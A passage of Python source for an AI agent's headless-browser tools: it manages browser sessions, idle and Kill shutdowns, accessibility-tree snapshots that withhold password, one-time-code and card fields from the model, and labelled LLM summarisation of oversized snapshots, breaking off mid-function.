_active_browser_sessions: dict[str, "AuthBrowser"] = {}


def get_active_browser_sessions() -> dict[str, "AuthBrowser"]:
    """Accessor for browse_page handler — returns the live dict
    (mutation is intentional). Used by _get_or_create_session."""
    return _active_browser_sessions


# Headless browsers kept for the `browse_page` JS fallback, one per agent.
# Deliberately separate from `_active_browser_sessions`: that registry is
# what the interactive `browser_*` tools resolve, and a fetch must never
# navigate the page an agent is holding refs into. Same idle sweep, same
# shutdown set — only the lookup is distinct.
_fetch_sessions: dict[str, "AuthBrowser"] = {}


def get_fetch_sessions() -> dict[str, "AuthBrowser"]:
    """Accessor for tests and shutdown — returns the live dict."""
    return _fetch_sessions


# The window sweep, the idle sweep and the Kill each release a session; the
# Kill runs on a thread of its own, so taking one out of its registry is a
# compare-and-pop under this lock, and only the caller that took it closes it.
_release_lock = threading.Lock()


def _take_session(registry: dict, agent_id: str, session: "AuthBrowser") -> bool:
    """Remove `session` from `registry` if it is still the one there; True when
    this caller removed it, and so is the one to close it."""
    with _release_lock:
        if registry.get(agent_id) is not session:
            return False
        registry.pop(agent_id, None)
        if registry is _active_browser_sessions:
            # What `_deregister` drops with it; it no longer finds the session there.
            _session_locks.pop(agent_id, None)
        return True


async def sweep_closed_windows() -> int:
    """Close headed sessions whose window the person has closed, and store
    what the still-open ones now hold.

    Separate from the idle sweep and running far more often, because the
    two answer different questions. Idle asks how long nobody has used a
    browser and can afford half an hour; this asks whether the window is
    still there at all, and the person who closed it expects the processes
    to go with it. Returns the number of sessions released.

    A window that is still there gets its cookie writeback on the same
    round trip: a sign-in the person is making reaches the vault while
    they make it, with no agent call to carry it (ADR-029, *Amendment
    2026-09-11 (third)* §2 — "saved as they make it"). Best-effort by
    contract: a writeback that raises or finds the thread busy is skipped
    to the next tick, and nothing in it may close the window.
    """
    released = 0
    for agent_id, session in list(_active_browser_sessions.items()):
        if not session._headed or _active_browser_sessions.get(agent_id) is not session:
            continue
        started = time.monotonic()
        try:
            gone = await _run_in_session(
                session, "window_is_gone",
                _touch=False, _timeout=WINDOW_PROBE_TIMEOUT_SECONDS,
            )
        except SessionBusyError as e:
            # An earlier call holds the channel; that says nothing about the window.
            log.debug("window probe skipped for %s: %s", agent_id, e)
            continue
        except Exception as e:
            # Includes the timeout. A session that does not answer is not a
            # closed window — it is a busy or wedged one, and closing it
            # would take a live page away. Skip it and ask again next tick;
            # the idle sweep is what eventually collects a wedged session.
            log.debug("window probe failed for %s: %s", agent_id, e)
            continue
        log.debug(
            "window probe for %s: gone=%s in %.0f ms",
            agent_id, gone, (time.monotonic() - started) * 1000,
        )
        if not gone:
            # Same `_touch=False` as the probe itself: the housekeeping's
            # own asking is not use, or no window would ever look idle.
            try:
                await _run_in_session(
                    session, "_persist_session_cookies", periodic=True,
                    _touch=False, _timeout=WINDOW_PROBE_TIMEOUT_SECONDS,
                )
            except Exception as e:
                # Includes busy, timeout and any writeback failure. The
                # window stays; the next tick asks again.
                log.debug(
                    "probe cookie writeback skipped for %s: %s", agent_id, e,
                )
            continue
        if not _take_session(_active_browser_sessions, agent_id, session):
            continue
        log.info("Window closed for %s — releasing the browser", agent_id)
        try:
            await _run_in_session(session, "close", _touch=False)
        except Exception as e:
            log.warning(
                "Error releasing %s after its window went away: %s", agent_id, e
            )
        released += 1
    return released


def _session_idle_seconds(session, now: float) -> float:
    """Seconds since anything used this session, by either clock.

    A visible window is opened so a person can sign in by hand, and while
    they do the agent is by construction silent — so its own traffic counts
    as use. A window whose page has gone quiet still ages out, which is the
    case the idle sweep exists for.
    """
    # 0.0 means "no page event", not a moment. Used as one in max() it
    # floored the agent's clock at the monotonic epoch (boot), so an age
    # older than the host's uptime read as the uptime.
    last = session._last_activity
    page_event = getattr(session, "_last_page_event", 0.0) or 0.0
    if page_event:
        last = max(last, page_event)
    return now - last


async def cleanup_idle_browser_sessions() -> int:
    """Close browser sessions idle longer than IDLE_TIMEOUT_SECONDS.

    Called periodically from a background task in service.py.
    Returns the number of sessions closed.
    """
    now = time.monotonic()
    closed = 0
    for registry, label in (
        (_active_browser_sessions, "browser session"),
        (_fetch_sessions, "fetch browser"),
    ):
        for agent_id, session in list(registry.items()):
            idle = _session_idle_seconds(session, now)
            if idle <= IDLE_TIMEOUT_SECONDS or not _take_session(registry, agent_id, session):
                continue
            page_event = getattr(session, "_last_page_event", 0.0) or 0.0
            # Which clock ran out, and on what window: without it a closed
            # session leaves nobody able to say why it was closed.
            log.info(
                "Closing idle %s for %s (idle %.0fs; last agent call %.0fs ago;"
                " last page event %s; headed=%s; url=%s)",
                label, agent_id, idle,
                now - session._last_activity,
                ("%.0fs ago" % (now - page_event)) if page_event else "never",
                getattr(session, "_headed", False),
                getattr(session, "_last_known_url", "") or "-",
            )
            try:
                await _run_in_session(session, "close")
            except Exception as e:
                log.warning("Error closing idle %s %s: %s", label, agent_id, e)
            closed += 1
    return closed


async def close_browser_sessions_of(agent_id: str, *, interactive_only: bool = False,
                                    why: str = "Kill") -> int:
    """The user's Kill: close this agent's browser sessions, interactive and fetch.

    The orderly close first, so the cookies are written back and the process
    registry records `browser_closed`; when it does not finish within
    `KILL_CLOSE_TIMEOUT_SECONDS` (often because the killed call itself still
    holds the session thread), the browser's processes are killed instead.
    A session a sweep has already taken is left to that sweep. Returns the
    number of sessions closed.

    `interactive_only` with `why`: the end of a turn someone other than the owner asked
    for (loop._end_foreign_turn, Zcode #154) closes the interactive window only; the fetch
    browser carries no identity."""
    closed = 0
    registries = [(_active_browser_sessions, "browser session")]
    if not interactive_only:
        registries.append((_fetch_sessions, "fetch browser"))
    for registry, label in registries:
        session = registry.get(agent_id)
        if session is None or not _take_session(registry, agent_id, session):
            continue
        log.info("%s: closing the %s of %s", why, label, agent_id)
        try:
            await _run_in_session(
                session, "close", _touch=False, _timeout=KILL_CLOSE_TIMEOUT_SECONDS,
            )
        except Exception as e:
            log.warning(
                "%s: the %s of %s did not close (%s: %s); killing its processes",
                why, label, agent_id, type(e).__name__, e,
            )
            session._force_kill_process()
            _active_camoufox_browsers.discard(session)
            session._shutdown_executor()
        closed += 1
    return closed


_session_locks: dict[str, tuple[Optional[asyncio.AbstractEventLoop], asyncio.Lock]] = {}

def _get_session_lock(agent_id: str) -> asyncio.Lock:
    """Return (creating if missing) a per-agent asyncio.Lock used by
    every `browser_*` tool handler to serialize concurrent calls
    against the same AuthBrowser instance (ADR-029 Task 006 §Failure
    handling). The cache stores the loop each lock was made for, and a
    lock is replaced only when the running loop is a different one
    (registry.py runs handlers on the service loop, or on a fresh loop when
    there is none or DPC_AGENT_TOOLS_THROWAWAY_LOOP=1). The loop is
    recorded here, never read back from the lock: `asyncio.Lock._loop`
    is None until first contended, so an unused lock looked foreign."""
    try:
        current_loop: Optional[asyncio.AbstractEventLoop] = asyncio.get_running_loop()
    except RuntimeError:
        current_loop = None
    entry = _session_locks.get(agent_id)
    if entry is not None and entry[0] is current_loop:
        return entry[1]
    lock = asyncio.Lock()
    _session_locks[agent_id] = (current_loop, lock)
    return lock


# The rules that decide a field is a secret, and the name resolution one of
# them reads. Its own string because `browser_select` asks the same question
# of the same element: a select this predicate withholds is the one the
# snapshot prints as `(N options)`, and a second copy of the rules is how the
# two would come to disagree.
_SECRET_FIELD_JS = """
  function getName(el) {
    const aria = el.getAttribute('aria-label');
    if (aria) return aria.trim().slice(0, 200);
    const labelledby = el.getAttribute('aria-labelledby');
    if (labelledby) {
      const ref = document.getElementById(labelledby);
      if (ref) return (ref.textContent || '').trim().slice(0, 200);
    }
    const placeholder = el.getAttribute('placeholder');
    if (placeholder) return placeholder.trim().slice(0, 200);
    const alt = el.getAttribute('alt');
    if (alt) return alt.trim().slice(0, 200);
    const title = el.getAttribute('title');
    if (title) return title.trim().slice(0, 200);
    const tag = el.tagName.toLowerCase();
    if (tag === 'a' || tag === 'button' ||
        tag === 'h1' || tag === 'h2' || tag === 'h3' ||
        tag === 'h4' || tag === 'h5' || tag === 'h6' ||
        tag === 'label' || tag === 'option' ||
        tag === 'span' || tag === 'strong' || tag === 'em' ||
        tag === 'p' || tag === 'li' || tag === 'td' || tag === 'th') {
      const txt = (el.innerText || el.textContent || '').trim();
      return txt.slice(0, 200);
    }
    return '';
  }
  // A secret is not always typed into type=password: a one-time code and a
  // card number go into ordinary fields — of any tag, since a card expiry is
  // usually a select — and `autocomplete` is one of the things on the page
  // that says so. Tokens, because the attribute is a list.
  const SECRET_AUTOCOMPLETE = new Set([
    'current-password', 'new-password', 'one-time-code',
    'cc-number', 'cc-csc',
  ]);
  function isSecretAutocomplete(el) {
    const tokens = (el.getAttribute('autocomplete') || '')
      .toLowerCase().trim().split(/\\s+/);
    return tokens.some(
      (t) => SECRET_AUTOCOMPLETE.has(t) || t.indexOf('cc-exp') === 0
    );
  }
  // Most forms never set `autocomplete`; what they do set is a telling name.
  // Boundaries are lookarounds rather than \\b, because JS counts `_` as a
  // word character — \\bpin\\b walks straight past user_pin and sms_otp. The
  // two sides are deliberately unequal: a letter on either side makes an
  // ordinary word (pinball, sultan), but a digit on the right is how forms
  // number a serial field — otp1, cvv2, ssn1 — so only the left side refuses
  // digits. A digit on the left stays open, which keeps every id ending in a
  // number printable. Left out on purpose: iban, account/routing number, pan.
  // Those are identifiers people read aloud, and catching them would blind
  // the agent to ordinary banking forms.
  const SECRET_NAME_RE = new RegExp([
    '(?<![a-z0-9])(otp|pin|csc|ssn|cvv|cvc|2fa|mfa|tan)(?![a-z])',
    'passw|pwd|passcode|passphrase|secret|token|api.?key',
    'one.?time|security.?code|verification.?code|verify.?code',
    'card.?(num|no(?![a-z]))',
    'cc.?(num|no(?![a-z])|csc|cvc|cvv|exp)',
  ].join('|'));
  const SECRET_NAME_ATTRS = ['name', 'id', 'aria-label', 'placeholder'];
  function isSecretName(el) {
    // Each attribute is read straight off the element and tested on its own:
    // getName() stops at the first one it finds, so a placeholder="Search"
    // would talk the walk out of a name="otp" sitting right beside it.
    // Lowercased, because the markup keeps the author's capitals.
    for (const attr of SECRET_NAME_ATTRS) {
      const v = (el.getAttribute(attr) || '').toLowerCase();
      if (v && SECRET_NAME_RE.test(v)) return true;
    }
    // The resolved name, on top of those four and never instead of them: it
    // is what carries title, alt and the text an aria-labelledby points at,
    // and it is the string the model reads beside the value. On its own it
    // could be masked, since it stops at its first source; as one more
    // disjunct it can only add secrecy.
    const resolved = (getName(el) || '').toLowerCase();
    if (resolved && SECRET_NAME_RE.test(resolved)) return true;
    // A <label for> or a wrapping <label> — the commonest way a real form
    // names a field, and nothing above reads one. `labels` is absent on
    // anything that is not a labelable control, hence the guard.
    const labels = el.labels;
    if (labels && labels.length) {
      for (let i = 0; i < labels.length; i++) {
        const label = labels[i];
        if (!label) continue;
        const text = (label.textContent || '')
          .trim().toLowerCase().slice(0, 200);
        if (text && SECRET_NAME_RE.test(text)) return true;
      }
    }
    return false;
  }
  function isMaskedByCss(el) {
    // -webkit-text-security turns an ordinary text input into a row of dots.
    // The page is hiding that content from the person in front of it, so it
    // is not ours to forward. An engine without the property reports
    // undefined, and getPropertyValue answers '' there rather than throwing.
    const style = window.getComputedStyle(el);
    if (!style) return false;
    const masking = typeof style.webkitTextSecurity === 'string'
      ? style.webkitTextSecurity
      : style.getPropertyValue('-webkit-text-security');
    return typeof masking === 'string' && masking !== '' && masking !== 'none';
  }
  // A disjunction, and never a chain of early returns: a channel may only add
  // secrecy, so no attribute a page happens to set can mask another.
  function isSecretField(el) {
    return isSecretAutocomplete(el) || isSecretName(el) || isMaskedByCss(el);
  }
"""


# The role rules of the snapshot walk, kept on their own so that a ref can be
# checked against the very rules that named it (`_REF_IDENTITY_JS`).
_A11Y_ROLE_JS = """
  const TAG_TO_ROLE = {
    'a': 'link', 'button': 'button',
    'input': 'textbox', 'textarea': 'textbox',
    'select': 'combobox', 'option': 'option',
    'h1': 'heading', 'h2': 'heading', 'h3': 'heading',
    'h4': 'heading', 'h5': 'heading', 'h6': 'heading',
    'nav': 'navigation', 'main': 'main', 'header': 'banner',
    'footer': 'contentinfo', 'aside': 'complementary',
    'form': 'form', 'section': 'region',
    'ul': 'list', 'ol': 'list', 'li': 'listitem',
    'table': 'table', 'tr': 'row', 'td': 'cell', 'th': 'columnheader',
    'img': 'img',
  };
  function getRole(el) {
    const r = el.getAttribute('role');
    if (r) return r;
    const tag = el.tagName.toLowerCase();
    if (tag === 'input') {
      const t = (el.getAttribute('type') || 'text').toLowerCase();
      if (t === 'checkbox') return 'checkbox';
      if (t === 'radio') return 'radio';
      if (t === 'button' || t === 'submit' || t === 'reset') return 'button';
      if (t === 'search') return 'searchbox';
      return 'textbox';
    }
    return TAG_TO_ROLE[tag] || '';
  }
"""


# What the element under a `data-dpc-el` mark is called right now: the role and
# the name the snapshot recorded for its ref, read by the same code.
_REF_IDENTITY_JS = "(el) => {\n" + _A11Y_ROLE_JS + _SECRET_FIELD_JS + """
  return {role: getRole(el) || 'generic', name: getName(el)};
}
"""


_A11Y_DOM_SNAPSHOT_JS = "(serial) => {\n" + _A11Y_ROLE_JS + _SECRET_FIELD_JS + """
  // Printing an input's value is opt-in, by type. The snapshot is assembled
  // into the agent's prompt and travels from there to a model provider, so a
  // type this list does not name — password, file, hidden, or whatever HTML
  // adds next — must read as a secret rather than as plain text. What stays
  // is the set whose content a form shows the person typing it anyway.
  const VALUE_INPUT_TYPES = new Set([
    'text', 'search', 'email', 'url', 'tel', 'number', 'range',
    'date', 'time', 'datetime-local', 'month', 'week', 'color',
  ]);
  // {value, withheld}: `withheld` says the field is filled without saying
  // with what, so the agent knows whether it still has to type there. Never
  // a length — that narrows the secret for free.
  function getValue(el) {
    const tag = el.tagName.toLowerCase();
    if (tag !== 'input' && tag !== 'textarea' && tag !== 'select') {
      return {value: '', withheld: false};
    }
    const raw = (el.value || '').toString();
    // Asked once, ahead of every per-tag branch: a card number lands in a
    // select as readily as in an input, and a one-time code in a textarea.
    if (isSecretField(el)) {
      return {value: '', withheld: raw.length > 0};
    }
    if (tag === 'input') {
      const t = (el.getAttribute('type') || 'text').toLowerCase();
      if (!VALUE_INPUT_TYPES.has(t)) {
        return {value: '', withheld: raw.length > 0};
      }
    }
    return {value: raw.slice(0, 200), withheld: false};
  }
  function isHidden(el) {
    if (el.getAttribute('aria-hidden') === 'true') return true;
    if (el.hidden) return true;
    const style = window.getComputedStyle(el);
    if (!style) return false;
    if (style.display === 'none') return true;
    if (style.visibility === 'hidden') return true;
    return false;
  }
  let nodeCount = 0;
  const MAX_NODES = 3000;
  // Stamp every visited element with an identity the Python side can turn
  // back into an exact locator. Without it a ref is only (role, name), and
  // that pair addresses nothing on a real page: an icon button has no name
  // at all, and a name that does exist is rarely unique.
  // Scoped by `serial` so marks left by earlier snapshots — on elements this
  // walk no longer reaches — cannot be mistaken for current ones.
  function walk(el) {
    if (!el || el.nodeType !== 1) return null;
    if (nodeCount >= MAX_NODES) return null;
    if (isHidden(el)) return null;
    const elId = serial + ':' + nodeCount;
    try { el.setAttribute('data-dpc-el', elId); } catch (e) { /* read-only DOM */ }
    nodeCount += 1;
    const role = getRole(el);
    const name = getName(el);
    const valueInfo = getValue(el);
    // A select is the one control whose secret sits in its children rather
    // than in its value: an option is a node of its own, named by its text,
    // and on a card picker that text is the last four digits. Withholding
    // the value while printing the list withholds nothing.
    // Decided on the predicate and not on whether something is selected: an
    // untouched card picker lists the same cards. What survives is a count,
    // so the agent still knows there is a choice here. Ordinary selects keep
    // their options — the snapshot mirrors the screen.
    const optionsWithheld =
      el.tagName.toLowerCase() === 'select' && isSecretField(el);
    const children = [];
    // Counted with a descendant query, since <optgroup> puts a level between.
    const optionCount = optionsWithheld
      ? el.querySelectorAll('option').length : 0;
    if (!optionsWithheld) {
      for (const child of el.children) {
        const sub = walk(child);
        if (sub) children.push(sub);
      }
      if (el.shadowRoot) {
        for (const child of el.shadowRoot.children) {
          const sub = walk(child);
          if (sub) children.push(sub);
        }
      }
    }
    if (!role && !name && children.length === 0) {
      let directText = '';
      for (const node of el.childNodes) {
        if (node.nodeType === 3) {
          const t = node.textContent.trim();
          if (t) directText += (directText ? ' ' : '') + t;
        }
      }
      if (directText) return {role: 'generic', name: directText.slice(0, 200), value: '', withheld: false, hidden: false, children: [], el: elId};
      return null;
    }
    const secretField = isSecretField(el) || (
      el.tagName.toLowerCase() === 'input' &&
      !VALUE_INPUT_TYPES.has((el.getAttribute('type') || 'text').toLowerCase())
    );
    return {
      role: role || 'generic',
      name: name,
      value: valueInfo.value,
      withheld: valueInfo.withheld,
      secret: secretField,
      optionsWithheld: optionsWithheld,
      optionCount: optionCount,
      hidden: false,
      children: children,
      el: elId,
    };
  }
  return walk(document.body) || {role: 'generic', name: '', children: [], el: ''};
}
"""


_SELECT_PROBE_JS = "(el) => {\n" + _SECRET_FIELD_JS + """
  const tag = el.tagName.toLowerCase();
  if (tag !== 'select') {
    return {tag: tag, type: (el.getAttribute('type') || '').toLowerCase()};
  }
  const secret = isSecretField(el);
  // Counted with a descendant query, since <optgroup> puts a level between —
  // the same list the snapshot counts for `(N options)`, so an index read off
  // one addresses the same option in the other.
  const all = el.querySelectorAll('option');
  const options = [];
  // A withheld select's options do not leave the page at all: the walk
  // collects none either, and what is never read cannot be printed by
  // mistake further down.
  if (!secret) {
    for (let i = 0; i < all.length; i++) {
      const group = all[i].parentElement;
      const inDisabledGroup = !!(
        group && group.tagName === 'OPTGROUP' && group.disabled
      );
      options.push({
        index: i,
        value: all[i].value,
        label: (all[i].label || all[i].textContent || '').trim().slice(0, 200),
        disabled: !!all[i].disabled || inDisabledGroup,
      });
    }
  }
  return {
    tag: tag, secret: secret, multiple: !!el.multiple,
    disabled: !!el.disabled, optionCount: all.length, options: options,
  };
}
"""


_SELECT_CHOSEN_JS = "(el) => {\n" + _SECRET_FIELD_JS + """
  if (isSecretField(el)) return {secret: true};
  const opt = el.selectedOptions && el.selectedOptions[0];
  return {
    secret: false,
    value: opt ? opt.value : el.value,
    label: opt ? (opt.label || opt.textContent || '').trim().slice(0, 200) : '',
  };
}
"""


_SCROLL_VIEWPORT_JS = """
(delta) => {
  const x = window.innerWidth / 2;
  const y = window.innerHeight / 2;
  let el = document.elementFromPoint(x, y);
  let scroller = null;
  while (el && el !== document.body) {
    const s = window.getComputedStyle(el);
    const overflowY = s.overflowY;
    if ((overflowY === 'auto' || overflowY === 'scroll' || overflowY === 'overlay')
        && el.scrollHeight > el.clientHeight) {
      scroller = el;
      break;
    }
    el = el.parentElement;
  }
  if (!scroller) {
    scroller = document.scrollingElement || document.documentElement;
  }
  const before = scroller.scrollTop;
  scroller.scrollBy({top: delta, behavior: 'instant'});
  const after = scroller.scrollTop;
  const tag = scroller.tagName.toLowerCase();
  const idPart = scroller.id ? ('#' + scroller.id) : '';
  const clsPart = scroller.className && typeof scroller.className === 'string'
    ? ('.' + scroller.className.trim().split(/\\s+/).slice(0, 2).join('.'))
    : '';
  const rect = scroller.getBoundingClientRect();
  return {
    scrolled: after - before,
    before: before,
    after: after,
    height: scroller.scrollHeight,
    client: scroller.clientHeight,
    target: tag + idPart + clsPart,
    centerX: Math.round(rect.left + rect.width / 2),
    centerY: Math.round(rect.top + rect.height / 2),
  };
}
"""


_DETECT_SCROLLABLE_CONTAINERS_JS = """
() => {
  const results = [];
  const all = document.querySelectorAll('*');
  for (const el of all) {
    const s = window.getComputedStyle(el);
    const ov = s.overflowY;
    if ((ov === 'auto' || ov === 'scroll' || ov === 'overlay')
        && el.scrollHeight > el.clientHeight + 20) {
      const tag = el.tagName.toLowerCase();
      const id = el.id ? ('#' + el.id) : '';
      const cls = el.className && typeof el.className === 'string'
        ? ('.' + el.className.trim().split(/\\s+/).filter(Boolean).slice(0, 3).join('.'))
        : '';
      const selector = tag + id + cls;
      const children = el.children;
      let childTag = '', childCls = '';
      if (children.length > 0) {
        const fc = children[0];
        childTag = fc.tagName.toLowerCase();
        const fcCls = fc.className && typeof fc.className === 'string'
          ? ('.' + fc.className.trim().split(/\\s+/).filter(Boolean).slice(0, 2).join('.'))
          : '';
        childCls = childTag + fcCls;
      }
      results.push({
        container: selector,
        itemCount: children.length,
        itemSelector: childCls,
        scrollHeight: el.scrollHeight,
        clientHeight: el.clientHeight,
      });
    }
  }
  return results;
}
"""


_A11Y_INTERACTIVE_ROLES: frozenset[str] = frozenset({
    "button", "link", "textbox", "checkbox", "combobox",
    "menuitem", "tab", "searchbox",
    "heading", "radio", "slider", "spinbutton", "switch",
    "option", "treeitem",
})
_A11Y_VALUE_ROLES: frozenset[str] = frozenset({
    "textbox", "searchbox", "combobox", "spinbutton", "slider",
})
_A11Y_SKIP_WRAPPER_ROLES: frozenset[str] = frozenset({
    "generic", "presentation", "none",
})
# Stands where the value would, for a field the walk refused to read. The
# agent needs "filled, not yours to see" — without it a password field with
# a password in it is indistinguishable from an empty one.
_A11Y_WITHHELD_VALUE = "[withheld]"


def _a11y_option_count(count: int) -> str:
    """Stands where a withheld select's options would. The agent needs
    "there is a list here and it is not yours to read" — a bare
    `[withheld]` combobox reads as a field to type into."""
    return f"({count} option{'' if count == 1 else 's'})"


def _build_a11y_tree(root: dict) -> tuple[str, dict]:
    """Render `root` (Playwright accessibility snapshot) as
    (tree_text, refs_map). Hidden + aria-hidden nodes are dropped;
    nameless wrapper roles (`generic`/`presentation`/`none`) collapse
    into their children to keep the tree readable for the agent."""
    refs: dict[str, dict] = {}
    counter = [0]
    lines: list[str] = []

    def walk(node: dict, depth: int) -> None:
        if not node or node.get("hidden"):
            return
        role = node.get("role", "")
        name = node.get("name", "")
        children = node.get("children", []) or []
        if role in _A11Y_SKIP_WRAPPER_ROLES and not name:
            for child in children:
                walk(child, depth)
            return
        ref_tag = ""
        if role in _A11Y_INTERACTIVE_ROLES:
            counter[0] += 1
            ref = f"@e{counter[0]}"
            refs[ref] = {"role": role, "name": name, "el": node.get("el", "")}
            ref_tag = f" [{ref}]"
        indent = "  " * depth
        line = f"{indent}- {role}"
        if name:
            line += f' "{name}"'
        value = node.get("value", "")
        if role in _A11Y_VALUE_ROLES:
            # The marker is asked for first, so that a node carrying both
            # cannot print the value: otherwise the rule that one excludes
            # the other would hold in the JS alone, and every later producer
            # of these dicts would have to be trusted to keep it.
            if node.get("withheld"):
                line += f" = {_A11Y_WITHHELD_VALUE}"
            elif value:
                line += f' = "{value}"'
        options_withheld = bool(node.get("optionsWithheld"))
        if options_withheld:
            line += f" {_a11y_option_count(int(node.get('optionCount') or 0))}"
        line += ref_tag
        lines.append(line)
        if options_withheld:
            # Read before the children, for the same reason the marker is
            # read before the value: a node that says its options are secret
            # must not print them, whoever handed them over.
            return
        for child in children:
            walk(child, depth + 1)

    walk(root, 0)
    return "\n".join(lines), refs


SNAPSHOT_SUMMARIZE_THRESHOLD = 8000

# The auxiliary summarizer must finish well inside the calling tool's own
# budget (browser_snapshot gets 60s). An unbounded call once ran for 10
# minutes on a video page: the tool timed out at 60s, the agent got
# nothing, retried until the loop guard killed the run — and the
# abandoned request went on billing tokens after the turn had ended.
SNAPSHOT_SUMMARIZE_TIMEOUT_SEC = 25

HTTP_ERROR_PREFIX = "⚠️ HTTP "


def _truncate_snapshot(
    snapshot_text: str, max_chars: int = SNAPSHOT_SUMMARIZE_THRESHOLD,
) -> str:
    """Phase 1 summarization: cut a snapshot at line boundaries so
    accessibility-tree entries are never split mid-line, then append a
    short marker telling the agent how many lines were dropped. No-op
    when `snapshot_text` already fits under `max_chars`."""
    if len(snapshot_text) <= max_chars:
        return snapshot_text
    lines = snapshot_text.split("\n")
    result: list[str] = []
    chars = 0
    reserve = 80
    for line in lines:
        if chars + len(line) + 1 > max_chars - reserve:
            break
        result.append(line)
        chars += len(line) + 1
    remaining = len(lines) - len(result)
    if remaining > 0:
        # The old marker read "use browser_snapshot for full content" and was
        # printed from inside browser_snapshot, so the advice pointed at the
        # call that had just truncated. The handle that actually returns the
        # whole tree is the raw flag.
        result.append(
            f"\n[... {remaining} of {len(lines)} lines truncated at"
            f" {max_chars} chars | full tree: browser_snapshot(raw=True)]"
        )
    return "\n".join(result)


def _audit_error(exc: BaseException) -> dict:
    """Audit fields for a failed browser action.

    The type alone does not identify the failure: `Error` covered both a
    strict-mode violation naming 24 matching buttons and unrelated
    Playwright refusals, and the record kept neither message. Reading the
    audit afterwards could establish that something failed and nothing
    about why. First line only — Playwright appends a call log that runs
    to dozens of lines.
    """
    message = str(exc).strip().split("\n", 1)[0]
    return {"error": type(exc).__name__, "error_message": message[:300]}


_REF_LINE_RE = re.compile(r"\[@e\d+\]")


def _split_actionable_lines(snapshot_text: str) -> tuple[list[str], str]:
    """Separate the lines that carry a `@eN` ref from everything else.

    A ref is the only thing on the page the agent can actually address.
    Handing the whole tree to a summarizing model and asking it to be
    concise loses them wholesale: a calendar of 31 day cells came back as
    the single line "Calendar showing August 2026 (day grid 1-31)", after
    which the agent had nothing to click and spent minutes guessing CSS
    selectors that timed out one by one.

    So the refs never reach the model. Only the prose around them does.
    """
    actionable: list[str] = []
    prose: list[str] = []
    for line in snapshot_text.split("\n"):
        (actionable if _REF_LINE_RE.search(line) else prose).append(line)
    return actionable, "\n".join(prose)


def _summary_notice(tree_chars: int, summary_chars: int, provider: str | None) -> str:
    """Say that what follows is a rewrite, not the page.

    The LLM path returned the auxiliary model's prose with no marker of any
    kind, so an agent could not tell a summarised snapshot from a real one:
    the only silent substitution in the tool set, and the one that is not
    about length at all. Everything the caller needs to judge it — that a
    model rewrote it, which model, how much was compressed, and the handle
    that returns the tree itself — belongs in front of the text.
    """
    return (
        f"[snapshot summarised by {provider or 'the configured summariser'}:"
        f" {tree_chars} chars of accessibility tree rewritten as"
        f" {summary_chars} chars of prose — this is a summary, not the tree."
        f" Interactive elements below are verbatim."
        f" Full tree: browser_snapshot(raw=True)]\n\n"
    )


def _rejoin_with_actionable(summary: str, actionable: list[str]) -> str:
    """Put the untouched ref lines back after the summarized prose.

    The result can exceed the threshold the summarization was asked to
    meet. That is deliberate: a snapshot under budget that the agent
    cannot act on is worse than one over it.
    """
    if not actionable:
        return summary
    block = "\n".join(actionable)
    if not summary:
        return block
    return f"{summary}\n\nInteractive elements (verbatim, refs intact):\n{block}"


_LLM_EXTRACT_WITH_TASK = (
    "You are a content extractor for a browser automation agent.\n\n"
    "The user's task is: {user_task}\n\n"
    "Given the following page snapshot (accessibility tree representation), "
    "extract and summarize the most relevant information for completing "
    "this task. Focus on:\n"
    "1. Text content relevant to the task "
    "(prices, descriptions, headings, important info)\n"
    "2. Navigation structure if relevant\n\n"
    "The interactive elements have already been separated out and will be "
    "appended to your answer verbatim. They are not in the text below — do "
    "not try to reproduce or refer to them.\n\n"
    "Page Snapshot (surrounding content only):\n{snapshot}\n\n"
    "Provide a concise summary of this content."
)

_LLM_EXTRACT_NO_TASK = (
    "Summarize this page snapshot, preserving:\n"
    "1. Key text content and headings\n"
    "2. Important information visible on the page\n\n"
    "The interactive elements have already been separated out and will be "
    "appended to your answer verbatim. They are not in the text below — do "
    "not try to reproduce or refer to them.\n\n"
    "Page Snapshot (surrounding content only):\n{snapshot}\n\n"
    "Provide a concise summary of this content."
)


def _turn_stopped(ctx: Any = None) -> bool:
    """Whether the user pressed Stop/Kill on this turn or Stop took the hold out of line."""
    hold = current_card_hold()
    if hold is not None and hold.taken_out:
        return True
    if ctx is None:
        return False
    for name in ("turn_stop_event", "turn_kill_event"):
        event = getattr(ctx, name, None)
        try:
            if event is not None and event.is_set():
                return True
        except Exception:
            pass
    return False


def _truncated_snapshot_notice(kept_chars: int, total_chars: int, reason: str) -> str:
    """Explicit explanation for the agent when a snapshot fell back to Phase 1 truncation."""
    return (
        f"[Page snapshot truncated to {kept_chars} of {total_chars} chars "
        f"(no summary: {reason}). All clickable refs are kept. "
        f"To see the rest: scroll, read the page in parts, or call browser_snapshot(raw=True).]"
    )


def _phase1_fallback(
    prose: str,
    actionable: list[str],
    max_chars: int,
    total_chars: int,
    reason: str,
) -> str:
    truncated = _truncate_snapshot(prose, max_chars)
    notice = _truncated_snapshot_notice(len(truncated), total_chars, reason)
    body = f"{truncated}\n{notice}" if truncated else notice
    return _rejoin_with_actionable(body, actionable)


async def _llm_summarize_snapshot(
    snapshot_text: str,
    user_task: str | None,
    llm_manager: Any,
    provider_alias: str | None = None,
    max_chars: int = SNAPSHOT_SUMMARIZE_THRESHOLD,
    ctx: Any = None,
) -> str:
    """Phase 2 summarization: route an oversized snapshot + the agent's
    current task through the LLM Manager (same path Sleep Consolidation
    uses) inside `a_background_call("snapshot_summarize")` so the
    summarizer runs only when already loaded on the card or remote,
    without swapping out the turn's model (~35 s). Falls back to Phase 1
    truncation with an explicit reason notice (preserving clickable refs)
    when llm_manager is None, stopped, unloaded, timed out, or raises."""
    total_chars = len(snapshot_text)
    if total_chars <= max_chars:
        return snapshot_text
    actionable, prose = _split_actionable_lines(snapshot_text)
    if llm_manager is None:
        return _phase1_fallback(
            prose, actionable, max_chars, total_chars, "no summarizer model is configured",
        )
    if _turn_stopped(ctx):
        return _phase1_fallback(
            prose, actionable, max_chars, total_chars, "the turn was stopped by user",
        )
    if user_task:
        prompt = _LLM_EXTRACT_WITH_TASK.format(
            user_task=user_task, snapshot=prose,
        )
    else:
        prompt = _LLM_EXTRACT_NO_TASK.format(snapshot=prose)
    try:
        with a_background_call("snapshot_summarize"):
            response = await asyncio.wait_for(
                llm_manager.query(prompt, provider_alias=provider_alias),
                timeout=SNAPSHOT_SUMMARIZE_TIMEOUT_SEC,
            )
        extracted = (response or "").strip()
        if extracted:
            return _rejoin_with_actionable(
                _summary_notice(total_chars, len(extracted), provider_alias)
                + extracted,
                actionable,
            )
        return _phase1_fallback(
            prose, actionable, max_chars, total_chars, "the summarizer returned an empty response",
        )
    except asyncio.TimeoutError:
